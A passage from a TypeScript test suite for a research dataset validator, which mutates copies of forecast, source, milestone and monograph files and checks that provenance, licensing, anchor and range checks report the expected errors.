      writeFileSync(findPath, `${readFileSync(findPath, 'utf-8').trimEnd()}\n${JSON.stringify(badFinding)}\n`, 'utf-8')

      // (6) Strip required monograph anchor "Verification-Rate" and (7) inject local file:// URI
      const monographPath = join(tmp, 'content', 'cognition', 'evolutionary-recency-inverse-moravec-law.md')
      const stripped = `${readFileSync(monographPath, 'utf-8').replace(/verification-rate/gi, 'omitted-rate')}\nSee file:///Users/example/local.md\n`
      writeFileSync(monographPath, stripped, 'utf-8')

      // (8) Prerequisite non-regression breach (embodied_models < 27)
      const vlaPath = join(tmp, 'data', 'robotics', 'embodied-models.jsonl')
      const vlaLines = readFileSync(vlaPath, 'utf-8')
        .split('\n')
        .filter((l) => l.trim().length > 0)
        .slice(0, 26)
      writeFileSync(vlaPath, `${vlaLines.join('\n')}\n`, 'utf-8')

      const rep = validateDataset(tmp)
      expect(rep.ok).toBe(false)
      expect(
        rep.errors.some((e) => e.message.includes('Pass 4bi P8.05 provenance violation: duplicate canonical_url'))
      ).toBe(true)
      expect(rep.errors.some((e) => e.message.includes('Pass 4bi P8.05 zero-synthetic-JSON-SHA guard violation'))).toBe(
        true
      )
      expect(
        rep.errors.some((e) =>
          e.message.includes('Pass 4bi zero-unreferenced src-p805-* linkage violation: "src-p805-synth-test"')
        )
      ).toBe(true)
      expect(rep.errors.some((e) => e.message.includes('Pass 4bi P8.05 source-isolation violation'))).toBe(true)
      expect(rep.errors.some((e) => e.message.includes('Pass 4bi anti-pop-science violation'))).toBe(true)
      expect(
        rep.errors.some((e) =>
          e.message.includes(
            'Pass 4bi P8.05 monograph anchor violation: missing required section anchor "Verification-Rate"'
          )
        )
      ).toBe(true)
      expect(rep.errors.some((e) => e.message.includes('Pass 4bi P8.05 monograph portability violation'))).toBe(true)
      expect(
        rep.errors.some((e) =>
          e.message.includes(
            'Pass 4bi P8.05 prerequisite non-regression violation: expected >= 27 embodied_models rows'
          )
        )
      ).toBe(true)
    } finally {
      rmSync(tmp, { recursive: true, force: true })
    }
  }, 30_000)

  test('Pass 4bi (P8.05): hard-fails when monograph is missing', () => {
    const tmp = mkdtempSync(join(tmpdir(), 'ai-research-p805-p4bi-missing-'))
    try {
      copyRepoToTmp(tmp)
      rmSync(join(tmp, 'content', 'cognition', 'evolutionary-recency-inverse-moravec-law.md'), { force: true })
      const rep = validateDataset(tmp)
      expect(rep.ok).toBe(false)
      expect(rep.errors.some((e) => e.message.includes('Pass 4bi P8.05 monograph lock violation'))).toBe(true)
    } finally {
      rmSync(tmp, { recursive: true, force: true })
    }
  }, 30_000)

  test('Pass 4bj (P8.06): hard-fails on portfolio shortfall, missing bucket, duplicate cluster, retro imbalance, degenerate band, pop-myth, dup/synthetic/unlinked src-p806-*, Finding #94 bleed, and monograph anchor/URI faults', () => {
    const tmp = mkdtempSync(join(tmpdir(), 'ai-research-p806-p4bj-'))
    try {
      copyRepoToTmp(tmp)

      // Mutate Ring 3C forecasts: drop 2027_2028 prereg row + duplicate cluster + flip retro 0->1 + degenerate band + pop myth
      const fcPath = join(tmp, 'data', 'audits', 'forecasts.jsonl')
      const fcRows = readFileSync(fcPath, 'utf-8')
        .split('\n')
        .filter((l) => l.trim().length > 0)
        .map((l) => JSON.parse(l) as Record<string, unknown>)
      const mutatedFc = fcRows
        .filter((r) => r.forecast_id !== 'fcst-pre-metr-mature-repo-rct-20pct-2028')
        .map((r) => {
          if (r.forecast_id === 'fcst-pre-bci-fda-clinical-pma-2030') {
            return { ...r, question_cluster_id: 'cluster-bci-invasive-speech-2030' }
          }
          if (r.forecast_id === 'fcst-pre-llm-ruler-1m-95pct-2029') {
            return { ...r, probability_low_0_to_1: r.probability_0_to_1 }
          }
          if (r.forecast_id === 'fcst-pre-noninvasive-reading-500wpm-rct-2035') {
            return { ...r, counter_evidence_summary: 'Debunked left-brain/right-brain split claim in test fixture.' }
          }
          if (r.forecast_id === 'fcst-retro-neuralink-first-human-2020') {
            return { ...r, outcome_resolved: 1, brier_score: 0.04, log_loss: 0.223144 }
          }
          return r
        })
      // Remove 2 more Ring 3C prereg rows to trigger < 15 portfolio shortfall
      let dropped = 0
      const shrunkFc = mutatedFc.filter((r) => {
        if (
          dropped < 2 &&
          r.forecast_domain === 'cognitive_bandwidth_and_bci' &&
          r.forecaster_type === 'ai_research_preregistered' &&
          r.question_cluster_id !== 'cluster-bci-invasive-speech-2030'
        ) {
          dropped += 1
          return false
        }
        return true
      })
      writeFileSync(fcPath, `${shrunkFc.map((r) => JSON.stringify(r)).join('\n')}\n`, 'utf-8')

      // Add duplicate URL, synthetic SHA, and unlinked src-p806-* source
      const srcPath = join(tmp, 'data', 'observations', 'sources.jsonl')
      const dupUrl = 'https://api.openalex.org/works/W2087704839'
      const synthSrc = {
        source_id: 'src-p806-synth-test',
        source_kind: 'paper',
        title: 'Synthetic P806 SHA Test',
        authors_or_org: 'Test Author',
        published_at: '2024-01-01',
        captured_at: '2026-12-29T00:00:00Z',
        canonical_url: dupUrl,
        wayback_url: null,
        license_spdx: 'CC0-1.0',
        storage_mode: 'metadata_only',
        content_sha256: createHash('sha256')
          .update(
            JSON.stringify({
              canonical_url: dupUrl,
              source_kind: 'paper',
              title: 'Synthetic P806 SHA Test',
              authors_or_org: 'Test Author',
              published_at: '2024-01-01'
            })
          )
          .digest('hex'),
        local_path: null,
        citation_count: null,
        citation_velocity_per_yr: null
      }
      writeFileSync(srcPath, `${readFileSync(srcPath, 'utf-8').trimEnd()}\n${JSON.stringify(synthSrc)}\n`, 'utf-8')

      // Add a non-permissive full_markdown_snapshot src-p806-* row to verify Pass 4bj rejects it
      const badSnapSrc = {
        source_id: 'src-p806-bad-snap-test',
        source_kind: 'paper',
        title: 'Non-Permissive Snapshot P8.06 Test Paper',
        authors_or_org: 'Test Author',
        published_at: '2024-01-01',
        captured_at: '2026-12-29T00:00:00Z',
        canonical_url: 'https://api.openalex.org/works/W9999999997',
        wayback_url: null,
        license_spdx: 'All-Rights-Reserved',
        storage_mode: 'full_markdown_snapshot',
        content_sha256: '0123456789abcdef0123456789abcdef0123456789abcdef0123456789abcdef',
        local_path: 'content/sources/open-cards/fake-p806.md',
        citation_count: null,
        citation_velocity_per_yr: null
      }
      writeFileSync(srcPath, `${readFileSync(srcPath, 'utf-8').trimEnd()}\n${JSON.stringify(badSnapSrc)}\n`, 'utf-8')

      // Inject non-src-p806-* bleed into P8.06 finding
      const findPath = join(tmp, 'data', 'synthesis', 'findings.jsonl')
      const findRows = readFileSync(findPath, 'utf-8')
        .split('\n')
        .filter((l) => l.trim().length > 0)
        .map((l) => JSON.parse(l) as Record<string, unknown>)
      const mutatedFindings = findRows.map((r) => {
        if (r.step_id === 'P8.06' && Array.isArray(r.source_ids)) {
          return { ...r, source_ids: [...r.source_ids, 'src-p805-moravec-1980'] }
        }
        return r
      })
      writeFileSync(findPath, `${mutatedFindings.map((r) => JSON.stringify(r)).join('\n')}\n`, 'utf-8')

      // Strip required anchor "Metaculus" and append file:// URI
      const monoPath = join(tmp, 'content', 'cognition', 'preregistered-cognition-forecasts.md')
      const stripped = `${readFileSync(monoPath, 'utf-8').replace(/metaculus/gi, 'omitted-platform')}\nSee file:///Users/example/local.md\n`
      writeFileSync(monoPath, stripped, 'utf-8')

      const rep = validateDataset(tmp)
      expect(rep.ok).toBe(false)
      expect(rep.errors.some((e) => e.message.includes('Pass 4bj P8.06 portfolio violation'))).toBe(true)
      expect(
        rep.errors.some((e) =>
          e.message.includes('Pass 4bj P8.06 horizon coverage violation: forward bucket "2027_2028"')
        )
      ).toBe(true)
      expect(
        rep.errors.some((e) =>
          e.message.includes(
            'Pass 4bj P8.06 cluster violation: duplicate question_cluster_id "cluster-bci-invasive-speech-2030"'
          )
        )
      ).toBe(true)
      expect(rep.errors.some((e) => e.message.includes('Pass 4bj P8.06 calibration balance violation'))).toBe(true)
      expect(rep.errors.some((e) => e.message.includes('Pass 4bj P8.06 probability band violation'))).toBe(true)
      expect(rep.errors.some((e) => e.message.includes('Pass 4bj anti-pop-science violation'))).toBe(true)
      expect(
        rep.errors.some((e) => e.message.includes('Pass 4bj P8.06 provenance violation: duplicate canonical_url'))
      ).toBe(true)
      expect(rep.errors.some((e) => e.message.includes('Pass 4bj P8.06 zero-synthetic-JSON-SHA guard violation'))).toBe(
        true
      )
      expect(
        rep.errors.some((e) =>
          e.message.includes('Pass 4bj zero-unreferenced src-p806-* linkage violation: "src-p806-synth-test"')
        )
      ).toBe(true)
      expect(
        rep.errors.some((e) =>
          e.message.includes(
            'Pass 4bj P8.06 storage_mode violation: "src-p806-synth-test" has disallowed storage_mode="metadata_only"'
          )
        )
      ).toBe(true)
      expect(
        rep.errors.some((e) => e.message.includes('Pass 4bj P8.06 local_path violation: "src-p806-synth-test"'))
      ).toBe(true)
      expect(
        rep.errors.some(
          (e) =>
            e.pass === 'schema' &&
            e.table === 'sources' &&
            e.message.includes(
              'storage_mode "full_markdown_snapshot" requires a permissive SPDX license; got "All-Rights-Reserved"'
            )
        )
      ).toBe(true)
      expect(rep.errors.some((e) => e.message.includes('Pass 4bj P8.06 source-isolation violation'))).toBe(true)
      expect(
        rep.errors.some((e) =>
          e.message.includes('Pass 4bj P8.06 monograph anchor violation: missing required section anchor "Metaculus"')
        )
      ).toBe(true)
      expect(rep.errors.some((e) => e.message.includes('Pass 4bj P8.06 monograph portability violation'))).toBe(true)
    } finally {
      rmSync(tmp, { recursive: true, force: true })
    }
  }, 30_000)

  test('Pass 4bj (P8.06): hard-fails when monograph is missing', () => {
    const tmp = mkdtempSync(join(tmpdir(), 'ai-research-p806-p4bj-missing-'))
    try {
      copyRepoToTmp(tmp)
      rmSync(join(tmp, 'content', 'cognition', 'preregistered-cognition-forecasts.md'), { force: true })
      const rep = validateDataset(tmp)
      expect(rep.ok).toBe(false)
      expect(rep.errors.some((e) => e.message.includes('Pass 4bj P8.06 monograph lock violation'))).toBe(true)
    } finally {
      rmSync(tmp, { recursive: true, force: true })
    }
  }, 30_000)

  test('Phase 8 W1: Pass 3e resolves brain_subsystems FKs and rejects dangling sub-* IDs', () => {
    const tmp = mkdtempSync(join(tmpdir(), 'ai-research-p8w1-p3e-'))
    try {
      copyRepoToTmp(tmp)
      const msPath = join(tmp, 'data', 'observations', 'milestones.jsonl')
      const origMs = readFileSync(msPath, 'utf-8').trimEnd()
      writeFileSync(
        msPath,
        `${[
          origMs,
          JSON.stringify({
            event_id: 'ms-p8w1-valid-subsystem',
            date: '2024-01-09',
            epoch_id: 'epoch-3-omni-open-convergence',
            category: 'infrastructure',
            title: 'Valid brain_subsystems FK test',
            summary: 'Verifies Pass 3e accepts canonical brain_subsystems IDs.',
            linked_entity_ids: ['sub-vestibular-balance-gyroscope'],
            source_id: 'src-p801-angelaki-cullen-2008'
          }),
          JSON.stringify({
            event_id: 'ms-p8w1-dangling-subsystem',
            date: '2024-01-09',
            epoch_id: 'epoch-3-omni-open-convergence',
            category: 'infrastructure',
            title: 'Dangling brain_subsystems FK test',
            summary: 'Verifies Pass 3e rejects dangling sub-* IDs.',
            linked_entity_ids: ['sub-nonexistent-circuit'],
            source_id: 'src-p801-angelaki-cullen-2008'
          })
        ].join('\n')}\n`,
        'utf-8'
      )
      const rep = validateDataset(tmp)
      expect(rep.ok).toBe(false)
      expect(
        rep.errors.some(
          (e) =>
            e.table === 'milestones' &&
            e.message.includes('ms-p8w1-valid-subsystem') &&
            e.message.includes('sub-vestibular-balance-gyroscope')
        )
      ).toBe(false)
      expect(
        rep.errors.some(
          (e) =>
            e.table === 'milestones' &&
            e.message.includes('ms-p8w1-dangling-subsystem') &&
            e.message.includes('sub-nonexistent-circuit')
        )
      ).toBe(true)
    } finally {
      rmSync(tmp, { recursive: true, force: true })
    }
  }, 30_000)

  test('Phase 8 W1: src-p8w1-* sources obey zero-URL-collision, non-bare-root, non-synthetic SHA & 100% linkage', () => {
    const srcRows = readFileSync(join(REPO_ROOT, 'data', 'observations', 'sources.jsonl'), 'utf-8')
      .split(/\r?\n/)
      .filter((l) => l.trim().length > 0)
      .map((l) => JSON.parse(l) as Record<string, unknown>)
    const bwRows = readFileSync(join(REPO_ROOT, 'data', 'cognition', 'human-ai-bandwidth.jsonl'), 'utf-8')
      .split(/\r?\n/)
      .filter((l) => l.trim().length > 0)
      .map((l) => JSON.parse(l) as Record<string, unknown>)

    const p8w1 = srcRows.filter((r) => typeof r.source_id === 'string' && r.source_id.startsWith('src-p8w1-'))
    expect(p8w1.length).toBe(2)

    const urlCounts = new Map<string, number>()
    for (const r of srcRows) {
      const url = typeof r.canonical_url === 'string' ? r.canonical_url : ''
      if (url) urlCounts.set(url, (urlCounts.get(url) ?? 0) + 1)
    }
    const citedIds = new Set<string>()
    for (const r of bwRows) {
      if (typeof r.source_id === 'string') citedIds.add(r.source_id)
      if (typeof r.independent_source_id === 'string') citedIds.add(r.independent_source_id)
    }
    for (const r of p8w1) {
      const sid = String(r.source_id)
      const url = String(r.canonical_url ?? '')
      expect(urlCounts.get(url)).toBe(1)
      expect(new URL(url).pathname).not.toBe('/')
      const sha = String(r.content_sha256 ?? '')
      expect(/^[0-9a-f]{64}$/.test(sha)).toBe(true)
      expect(/^(.)\1{63}$/.test(sha)).toBe(false)
      const syntheticHash = createHash('sha256')
        .update(
          JSON.stringify({
            canonical_url: r.canonical_url,
            source_kind: r.source_kind,
            title: r.title,
            authors_or_org: r.authors_or_org,
            published_at: r.published_at
          })
        )
        .digest('hex')
      expect(sha).not.toBe(syntheticHash)
      expect(citedIds.has(sid)).toBe(true)
      expect(['structured_digest_only', 'full_markdown_snapshot'].includes(String(r.storage_mode))).toBe(true)
      expect(typeof r.local_path === 'string' && r.local_path.length > 0).toBe(true)
      expect(existsSync(join(REPO_ROOT, String(r.local_path)))).toBe(true)
    }
  })

  test('Pass 4bk (Phase 8 W4): hard-fails on Wave 1 spine removal, dropped BCI sponsor, key_figures bleed, dossier/catalog/index/P8.06 regressions, Ring 2 blocker bleed, downgraded mechanism, synthetic src-p8w1 SHA, MIT flip, null SHA & missing OpenAlex citation', () => {
    const tmp = mkdtempSync(join(tmpdir(), 'ai-research-p4bk-neg-'))
    try {
      copyRepoToTmp(tmp)

      // Guard 1: drop bw-w1-bci-card-2024-nejm-speech-wpm, drop paradromics, bleed key_figures ID into Ring 3C milestone
      const bwPath = join(tmp, 'data', 'cognition', 'human-ai-bandwidth.jsonl')
      const bwLines = readFileSync(bwPath, 'utf-8')
        .split('\n')
        .filter((l) => l.trim().length > 0 && !l.includes('"bw-w1-bci-card-2024-nejm-speech-wpm"'))
      // Keep >= 59 rows by replacing one row's ID with a copy of a non-W1 row? Better: just verify Pass 4bk triggers when >= 59 rows; duplicate one non-W1 row with new obs_id
      const sampleBw = JSON.parse(bwLines[0] ?? '{}') as Record<string, unknown>
      bwLines.push(JSON.stringify({ ...sampleBw, obs_id: 'bw-p4bk-pad-row' }))
      writeFileSync(bwPath, `${bwLines.join('\n')}\n`, 'utf-8')

      const orgsPath = join(tmp, 'data', 'registries', 'orgs.yaml')
      const orgsYaml = readFileSync(orgsPath, 'utf-8').replace(/^- id: paradromics\n(?: {2}.*\n)+/m, '')
      writeFileSync(orgsPath, orgsYaml, 'utf-8')

      const msPath = join(tmp, 'data', 'observations', 'milestones.jsonl')
      const msRows = readFileSync(msPath, 'utf-8')
        .split('\n')
        .filter((l) => l.trim().length > 0)
        .map((l) => {
          const r = JSON.parse(l) as Record<string, unknown>
          if (r.event_id === 'ms-2019-08-brysbaert-238wpm-reading-meta') {
            return { ...r, linked_entity_ids: ['sub-written-text-vwfa-reading', 'sam-altman'] }
          }
          return r
        })
      writeFileSync(msPath, `${msRows.map((r) => JSON.stringify(r)).join('\n')}\n`, 'utf-8')

      // Guard 2: strip catalog anchor, drop open-card link in README, inject stale Wave 4 handoff into P8.06
      const catPath = join(tmp, 'content', 'cognition', 'brain-subsystems-and-bci-catalog.md')
      writeFileSync(
        catPath,
        readFileSync(catPath, 'utf-8').replaceAll('{#sub-vestibular-balance-gyroscope}', ''),
        'utf-8'
      )
      const cogReadmePath = join(tmp, 'content', 'cognition', 'README.md')
      writeFileSync(
        cogReadmePath,
        readFileSync(cogReadmePath, 'utf-8').replaceAll(
          '../sources/open-cards/p802-deepseek-open-infra-2025.md',
          './missing-card.md'
        ),
        'utf-8'
      )
      const p806Path = join(tmp, 'content', 'cognition', 'preregistered-cognition-forecasts.md')
      writeFileSync(
        p806Path,
        `${readFileSync(p806Path, 'utf-8')}\n\nhanding cleanly to **Convergence Wave 4**\n`,
        'utf-8'
      )

      // Guard 3: downgrade mech-evolutionary-recency, bleed src-p8* onto ring "2" blocker, inject #4966 onto Ring 1 blocker
      const mechPath = join(tmp, 'data', 'synthesis', 'mechanisms.yaml')
      writeFileSync(
        mechPath,
        readFileSync(mechPath, 'utf-8').replace(
          /(- id: mech-evolutionary-recency-inverse-moravec-prosthetic[\s\S]*?empirical_status:\s*)empirically_observed/,
          '$1theoretical_hypothesis'
        ),
        'utf-8'
      )
      const blkPath = join(tmp, 'data', 'registries', 'blockers.yaml')
      const blkYaml = readFileSync(blkPath, 'utf-8')
        .replace(
          /(id: blk\/continual-online-learning[\s\S]*?source_ids:\n)/,
          '$1    - src-p806-mc-4966-neuralink-fda\n'
        )
        .replace(/(ring: "2"[\s\S]*?source_ids:\n)/, '$1    - src-p801-zador-2019\n')
      writeFileSync(blkPath, blkYaml, 'utf-8')

      // Guard 4 & 5: synthetic JSON SHA + metadata_only on src-p8w1-*, flip DeepSeek Day 6 to MIT, null SHA on src-p801-*, null citation on src-p805-* paper
      const srcPath = join(tmp, 'data', 'observations', 'sources.jsonl')
      const srcRows = readFileSync(srcPath, 'utf-8')
        .split('\n')
        .filter((l) => l.trim().length > 0)
        .map((l) => {
          const r = JSON.parse(l) as Record<string, unknown>
          if (r.source_id === 'src-p8w1-olofsson-2014') {
            const syntheticHash = createHash('sha256')
              .update(
                JSON.stringify({
                  canonical_url: r.canonical_url,
                  source_kind: r.source_kind,
                  title: r.title,
                  authors_or_org: r.authors_or_org,
                  published_at: r.published_at
                })
              )
              .digest('hex')
            return { ...r, content_sha256: syntheticHash, storage_mode: 'metadata_only' }
          }
          if (r.source_id === 'src-p802-deepseek-open-infra-2025') {
            return { ...r, license_spdx: 'MIT' }
          }
          if (r.source_id === 'src-p801-zador-2019') {
            return { ...r, content_sha256: null }
          }
          if (r.source_id === 'src-p805-shannon-1948') {
            return { ...r, citation_count: null }
          }
          return r
        })
      writeFileSync(srcPath, `${srcRows.map((r) => JSON.stringify(r)).join('\n')}\n`, 'utf-8')

      const rep = validateDataset(tmp)
      expect(rep.ok).toBe(false)
      expect(
        rep.errors.some((e) =>
          e.message.includes(
            'Pass 4bk Wave 1 spine violation: missing required row "bw-w1-bci-card-2024-nejm-speech-wpm"'
          )
        )
      ).toBe(true)
      expect(
        rep.errors.some((e) => e.message.includes('Pass 4bk Wave 1 BCI sponsor violation: missing org "paradromics"'))
      ).toBe(true)
      expect(rep.errors.some((e) => e.message.includes('Pass 4bk Wave 1 milestones isolation violation'))).toBe(true)
      expect(
        rep.errors.some((e) =>
          e.message.includes('Pass 4bk Wave 3 catalog anchor violation: missing "{#sub-vestibular-balance-gyroscope}"')
        )
      ).toBe(true)
      expect(
        rep.errors.some((e) =>
          e.message.includes('Pass 4bk Wave 3 index parity violation: README missing CC0-1.0 open-card link')
        )
      ).toBe(true)
      expect(rep.errors.some((e) => e.message.includes('Pass 4bk Wave 4 handoff violation'))).toBe(true)
      expect(rep.errors.some((e) => e.message.includes('Pass 4bk Wave 3 mechanism violation'))).toBe(true)
      expect(rep.errors.some((e) => e.message.includes('Pass 4bk Wave 3 blocker coupling violation'))).toBe(true)
      expect(rep.errors.some((e) => e.message.includes('Pass 4bk Wave 3 blocker isolation violation'))).toBe(true)
      expect(
        rep.errors.some((e) =>
          e.message.includes(
            'Pass 4bk Phase 8 provenance violation: storage_mode="metadata_only" regression on "src-p8w1-olofsson-2014"'
          )
        )
      ).toBe(true)
      expect(
        rep.errors.some((e) => e.message.includes('Pass 4bk Phase 8 zero-synthetic-JSON-SHA guard violation'))
      ).toBe(true)
      expect(
        rep.errors.some((e) =>
          e.message.includes('Pass 4bk Phase 8 CC0-1.0 open-card lock violation: "src-p802-deepseek-open-infra-2025"')
        )
      ).toBe(true)
      expect(
        rep.errors.some((e) =>
          e.message.includes('Pass 4bk Phase 8 honest-null SHA violation: non-whitelisted source "src-p801-zador-2019"')
        )
      ).toBe(true)
      expect(
        rep.errors.some((e) =>
          e.message.includes('Pass 4bk Phase 8 honest-null citation violation: paper "src-p805-shannon-1948"')
        )
      ).toBe(true)
    } finally {
      rmSync(tmp, { recursive: true, force: true })
    }
  }, 30_000)

  test('Phase 8 Wave 4: CITATION.cff matches Croissant metadata version, active doc headers carry zero superseded Phase 7 banners, ATTRIBUTION.md fixes MIT->CC0-1.0, and P8.06 clears Wave 4 handoff', () => {
    const cff = readFileSync(join(REPO_ROOT, 'CITATION.cff'), 'utf-8')
    const versionMatch = cff.match(/^version:\s*"([^"]+)"/m)
    expect(versionMatch).not.toBeNull()
    const cffVersion = versionMatch?.[1] ?? ''
    expect(cffVersion).toBe(buildCroissantMetadata([]).version)

    const staleBanners = [
      '82,160',
      '82,147',
      '55/59',
      '0.7.0-phase7',
      '2,394',
      '`66` SQL views / `67` JSON exports',
      '`99` repo-wide'
    ]
    const headerDocs = [
      'README.md',
      'SPEC.md',
      'content/models/README.md',
      'content/macro/README.md',
      'content/macro/supply-chain-country-geography.md',
      'content/robotics/README.md',
      'content/robotics/comparative-labor-and-robot-density.md',
      'content/people/README.md',
      'content/cognition/README.md'
    ]
    for (const relPath of headerDocs) {
      const header = readFileSync(join(REPO_ROOT, relPath), 'utf-8').split('\n').slice(0, 12).join('\n')
      for (const banner of staleBanners) {
        expect(header.includes(banner), `${relPath} header contains stale Phase 7 banner "${banner}"`).toBe(false)
      }
    }

    const attrib = readFileSync(join(REPO_ROOT, 'ATTRIBUTION.md'), 'utf-8')
    const deepseekLine = attrib.split('\n').find((l) => l.includes('deepseek-ai/open-infra-index')) ?? ''
    expect(deepseekLine).toContain('**CC0-1.0**')
    expect(deepseekLine.includes('**MIT**')).toBe(false)
    expect(attrib.includes('metadata_only')).toBe(false)

    const p806 = readFileSync(join(REPO_ROOT, 'content/cognition/preregistered-cognition-forecasts.md'), 'utf-8')
    expect(p806.includes('handing cleanly to **Convergence Wave 4**')).toBe(false)
    expect(p806.includes('Handoff to Convergence Wave 4')).toBe(false)
  })

  test('Phase 8 Red-Team R1: P8.02 watts direction, bits/J reading-vs-speech denominators, and 6/6 Ring 3C Paper X Wave 1-2 sync parity', () => {
    const p802 = readFileSync(join(REPO_ROOT, 'content/cognition/human-ai-bandwidth-benchmarks.md'), 'utf-8')
    expect(p802).not.toMatch(/~7\.0×`?\s+brain symbolic reading/)
    expect(p802).not.toMatch(/~18\.9×`?\s+brain symbolic reading/)
    expect(p802).toContain('~6.8×')
    expect(p802).toContain('~7.0×')
    expect(p802).toContain('~18.5×')
    expect(p802).toContain('~18.9×')
    expect(p802).toContain('lower_is_better_ai_over_human_cost_penalty')

    const powerRowLine = p802.split('\n').find((l) => l.includes('`bw-conscious-power-watts`')) ?? ''
    expect(powerRowLine).toContain('lower_is_better (cost penalty, a/h)')
    expect(powerRowLine).not.toContain('| `higher_is_better` |')

    const findings = readFileSync(join(REPO_ROOT, 'data/synthesis/findings.jsonl'), 'utf-8')
      .trim()
      .split('\n')
      .map(
        (line) =>
          JSON.parse(line) as {
            finding_id: string
            step_id: string
            quantitative_effect_summary: string
          }
      )
    const ring3cSteps = ['P8.01', 'P8.02', 'P8.03', 'P8.04', 'P8.05', 'P8.06']
    const ring3cFindings = findings.filter((f) => ring3cSteps.includes(f.step_id))
    expect(ring3cFindings.length).toBe(6)
    for (const f of ring3cFindings) {
      expect(f.quantitative_effect_summary).toMatch(/Wave 1-2 sync|Wave 2/)
    }
    const f90 = ring3cFindings.find(
      (f) => f.finding_id === 'find-human-ai-bandwidth-asymmetry-and-power-context-bounds-2026'
    )
    expect(f90).toBeDefined()
    expect(f90?.quantitative_effect_summary).toContain('59 live rows')
    expect(f90?.quantitative_effect_summary).toContain('lower_is_better_ai_over_human_cost_penalty')
    expect(f90?.quantitative_effect_summary).toContain('p802-deepseek-open-infra-2025.md')
  })

  test('Phase 8 Red-Team R2: Pass 4bf locks 4-way human_ai_bandwidth invariants and P8.06 fixes #9551 ~3.2h arithmetic', () => {
    const tmp = mkdtempSync(join(tmpdir(), 'ai-research-p8-r2-'))
    try {
      copyRepoToTmp(tmp)

      const bwPath = join(tmp, 'data', 'cognition', 'human-ai-bandwidth.jsonl')
      const rows = readFileSync(bwPath, 'utf-8')
        .split('\n')
        .filter((l) => l.trim().length > 0)
        .map((l) => JSON.parse(l) as Record<string, unknown>)

      for (const r of rows) {
        if (r.obs_id === 'bw-auditory-conversation-listen-wpm') {
          r.ai_comparator_model_id = 'deepseek/deepseek-r1'
        } else if (r.obs_id === 'bw-speech-production-rate-wpm') {
          r.ai_metric_value = -500
        } else if (r.obs_id === 'bw-reading-silent-fiction-wpm') {
          r.human_ci_or_range_low = 200
          r.human_ci_or_range_high = 250
          r.human_metric_value = 160
        } else if (r.obs_id === 'bw-visual-rsvp-gist-ms') {
          r.human_ci_or_range_low = 250
          r.human_ci_or_range_high = null
        }
      }
      writeFileSync(bwPath, `${rows.map((r) => JSON.stringify(r)).join('\n')}\n`, 'utf-8')

      const rep = validateDataset(tmp)
      expect(rep.ok).toBe(false)
      expect(
        rep.errors.some(
          (e) =>
            e.message.includes('Pass 4bf partial-null violation') &&
            e.message.includes('bw-auditory-conversation-listen-wpm')
        )
      ).toBe(true)
      expect(
        rep.errors.some(
          (e) =>
            e.message.includes('Pass 4bf paired non-positive value violation') &&
            e.message.includes('bw-speech-production-rate-wpm')
        )
      ).toBe(true)
      expect(
        rep.errors.some(
          (e) =>
            e.message.includes('Pass 4bf CI containment violation') &&
            e.message.includes('bw-reading-silent-fiction-wpm')
        )
      ).toBe(true)
      expect(
        rep.errors.some(
          (e) => e.message.includes('Pass 4bf partial CI violation') && e.message.includes('bw-visual-rsvp-gist-ms')
        )
      ).toBe(true)
    } finally {
      rmSync(tmp, { recursive: true, force: true })
    }

    const p806 = readFileSync(join(REPO_ROOT, 'content/cognition/preregistered-cognition-forecasts.md'), 'utf-8')
    expect(p806).not.toContain('~27 hours after')
    expect(p806).toContain('~3.2 hours (3h 12m 48s) after')
    expect(p806).toContain('recency_weighted.history')
  }, 30_000)

  test('Phase 8 Red-Team R4: Pass 4be latency/zero-power, Pass 4bj 4-way cognition_forecasts, and Pass 4bk case-insensitive hub-URL guards', () => {
    const tmp = mkdtempSync(join(tmpdir(), 'ai-research-p8-r4-'))
    try {
      copyRepoToTmp(tmp)

      // D2: Pass 4be partial latency, both-null latency, and zero metabolic power
      const subPath = join(tmp, 'data', 'cognition', 'brain-subsystems.yaml')
      const subs = Bun.YAML.parse(readFileSync(subPath, 'utf-8')) as Record<string, unknown>[]
      for (const s of subs) {
        if (s.id === 'sub-vestibular-balance-gyroscope') {
          s.processing_latency_ms_low = 20
          s.processing_latency_ms_high = null
        } else if (s.id === 'sub-chemosensory-olfaction-gustation') {
          s.processing_latency_ms_low = null
          s.processing_latency_ms_high = null
        } else if (s.id === 'sub-auditory-spatial-acoustic') {
          s.metabolic_power_share_pct_est = 0
        }
      }
      writeFileSync(subPath, `${Bun.YAML.stringify(subs, null, 2)}\n`, 'utf-8')

      // D3: Pass 4bj quarantined #4966, prereg issuer_org_id, external missing links, and external partial/null/degenerate bands
      const fcPath = join(tmp, 'data', 'audits', 'forecasts.jsonl')
      const fcRows = readFileSync(fcPath, 'utf-8')
        .split('\n')
        .filter((l) => l.trim().length > 0)
        .map((l) => JSON.parse(l) as Record<string, unknown>)
      for (const r of fcRows) {
        if (r.forecast_id === 'fcst-pre-bci-fda-clinical-pma-2030') {
          r.source_id = 'src-p806-mc-4966-neuralink-fda'
        } else if (r.forecast_id === 'fcst-pre-bci-fda-elective-healthy-2035') {
          r.issuer_org_id = 'metaculus'
        } else if (r.forecast_id === 'fcst-mc-23937-brain-to-brain-2049') {
          r.linked_blocker_ids = []
        } else if (r.forecast_id === 'fcst-mc-372-wbe-before-hlai-2040') {
          r.linked_regime_ids = []
        } else if (r.forecast_id === 'fcst-mc-2955-musk-implant-by-2035') {
          r.probability_low_0_to_1 = 0.2
          r.probability_high_0_to_1 = null
        } else if (r.forecast_id === 'fcst-lab-neuralink-elective-bci-2035') {
          r.probability_low_0_to_1 = null
          r.probability_high_0_to_1 = null
        } else if (r.forecast_id === 'fcst-mc-4319-us-college-attendance-2040') {
          r.probability_low_0_to_1 = 0.311
        }
      }
      writeFileSync(fcPath, `${fcRows.map((r) => JSON.stringify(r)).join('\n')}\n`, 'utf-8')

      // D4: Pass 4bk case-insensitive generic hub URLs (/press, /PRESS/, /investors, /INVESTORS/)
      const srcPath = join(tmp, 'data', 'observations', 'sources.jsonl')
      const srcRows = readFileSync(srcPath, 'utf-8')
        .split('\n')
        .filter((l) => l.trim().length > 0)
        .map((l) => JSON.parse(l) as Record<string, unknown>)
      const hubUrls = [
        'https://example.org/press',
        'https://example.org/PRESS/',
        'https://example.org/investors',
        'https://example.org/INVESTORS/'
      ]
      let mutatedHubCount = 0
      for (const r of srcRows) {
        if (
          mutatedHubCount < hubUrls.length &&
          typeof r.source_id === 'string' &&
          r.source_id.startsWith('src-p801-')
        ) {
          r.canonical_url = hubUrls[mutatedHubCount]
          mutatedHubCount += 1
        }
      }
      expect(mutatedHubCount).toBe(4)
